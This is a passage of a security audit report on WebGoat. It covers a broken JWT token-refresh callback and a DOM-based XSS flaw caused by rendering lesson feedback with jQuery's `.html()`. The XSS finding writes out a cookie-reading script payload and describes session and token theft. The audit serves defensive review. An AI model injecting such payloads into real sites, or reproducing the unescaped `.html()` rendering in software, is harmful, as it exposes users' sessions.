- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:38-39`
- **CWE**: CWE-694
- **Evidence**:
```javascript
function () {
    localStorage.setItem('access_token', apiToken);
    localStorage.setItem('refresh_token', refreshToken);
}
```
- **Explanation**: The success callback references undefined variables `apiToken` and `refreshToken` instead of using the server's response, and it writes to a key `refresh_token` while `newToken()` reads from `refreshToken` (line 28/31 read `refreshToken`/`refresh_token` inconsistently). As a result the refresh flow silently corrupts or fails to update stored tokens. Beyond being broken, this indicates the token-refresh security flow was "temporarily disabled ... for now we can go live" (line 26) — security controls were disabled to ship, meaning expired-session/rotation protections are not actually enforced in the deployed flow.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS via untrusted feedback/output rendered with `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173,180` (also `157`)
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},
...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
...
onErrorResponse: function (data, b, c) {
    ...
    if (data.status == 403) {
        this.renderFeedback(data.responseText);
    }
```
- **Explanation**: The lesson AJAX responses (`data.feedback`, `data.output`) are echoed back into the DOM with jQuery's `.html()`, which parses and executes embedded HTML/JavaScript instead of escaping it. In WebGoat, assignment output routinely reflects user-supplied input (that is the point of several lessons, e.g. injecting HTML/script payloads), so a user who submits `<img src=x onerror=alert(document.cookie)>` (or any payload) will have that payload executed in their own browser session — and any content the server includes (e.g., stored/shared lesson state, or error `responseText` from a 403 response) becomes an injection vector. The `removeSlashesFromJSON` helper actively strips backslash escape sequences (`\\(.)` → `$1`), destroying any remaining escaping of quotes/backslashes and making payload construction easier. Since the app runs authenticated users' sessions, exploitation allows session/CSRF-token theft and full action-on-behalf-of-user within the application. The correct fix is to insert this content with `.text()` (or sanitize/escape it server-side) rather than `.html()`.
